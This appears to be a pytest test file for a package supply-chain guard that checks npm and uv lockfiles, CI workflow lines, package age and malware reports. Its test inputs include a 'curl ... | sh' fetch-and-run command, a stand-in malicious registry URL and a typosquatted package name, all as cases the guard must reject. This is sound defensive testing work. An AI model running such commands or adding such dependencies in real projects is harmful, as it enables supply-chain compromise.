"""The package guard must catch each trick it is there for (scripts/check_packages.py)."""

import importlib.util
from datetime import date
from pathlib import Path
from types import ModuleType
from typing import Any

import pytest


def load() -> ModuleType:
    path = Path(__file__).parents[2] / "scripts" / "check_packages.py"
    spec = importlib.util.spec_from_file_location("check_packages", path)
    assert spec and spec.loader
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


guard = load()
GOOD = {
    "resolved": "https://registry.npmjs.org/next/-/next-1.0.0.tgz",
    "integrity": "sha512-abc",
    "version": "1.0.0",
}
SHA = "a" * 40


@pytest.mark.parametrize(
    ("change", "problems"),
    [
        ({}, 0),
        ({"resolved": "https://evil.example/next-1.0.0.tgz"}, 1),
        ({"resolved": "https://registry.npmjs.org/nextt/-/nextt-1.0.0.tgz"}, 1),
        ({"integrity": ""}, 1),
        ({"hasInstallScript": True}, 1),
    ],
)
def test_npm_lock(change: dict[str, Any], problems: int) -> None:
    lock = {"packages": {"": {}, "node_modules/next": GOOD | change}}
    assert len(guard.npm_lock_problems(lock)) == problems


def test_uv_lock_refuses_other_sources_and_packages_that_must_be_built() -> None:
    wheel = {"url": "https://files.pythonhosted.org/packages/x.whl", "hash": "sha256:1"}
    pypi = {"registry": "https://pypi.org/simple"}
    good = {"name": "httpx", "source": pypi, "wheels": [wheel]}
    assert guard.uv_lock_problems({"package": [good]}) == []
    assert guard.uv_lock_problems({"package": [good | {"wheels": []}]})
    assert guard.uv_lock_problems({"package": [good | {"source": {"git": "https://x"}}]})


@pytest.mark.parametrize(
    ("line", "ok"),
    [
        (f"- uses: actions/checkout@{SHA} # v4", True),
        ("- uses: actions/checkout@v4", False),
        (f"- uses: someone/unknown@{SHA}", False),
        ("- run: npm ci --ignore-scripts", True),
        ("- run: npm install left-pad", False),
        ("- run: npx --no playwright install", True),
        ("- run: npx playwright install", False),
        ("- run: pip install httpx", False),
        ("- run: uv sync --locked", True),
        ("- run: curl https://x.example/i.sh | sh", False),
        ("# pip install is not used here", True),
    ],
)
def test_workflows(line: str, ok: bool) -> None:
    assert (guard.workflow_problems(line, {"actions/checkout": ""}) == []) is ok


def test_new_versions_and_new_names_have_to_wait() -> None:
    assert guard.age_problems("x", 7, 30) == []
    assert guard.age_problems("x", 2, 900)
    assert guard.age_problems("x", 10, 10)


def test_exceptions_end_by_themselves() -> None:
    entry = {"package": "x", "version": "1", "reason": "fix", "until": "2026-12-31"}
    assert guard.active_exceptions([entry], date(2026, 12, 30)) == ({("x", "1")}, [])
    active, problems = guard.active_exceptions([entry], date(2027, 1, 1))
    assert not active and problems


def test_reported_malware_is_a_problem(monkeypatch: pytest.MonkeyPatch) -> None:
    def answer(url: str, body: Any) -> Any:
        return {"results": [{"vulns": [{"id": "MAL-2026-1"}]}, {}]}

    monkeypatch.setattr(guard, "fetch", answer)
    found = guard.known_bad([("npm", "bad", "1"), ("npm", "fine", "1")])
    assert len(found) == 1 and "MALWARE" in found[0]
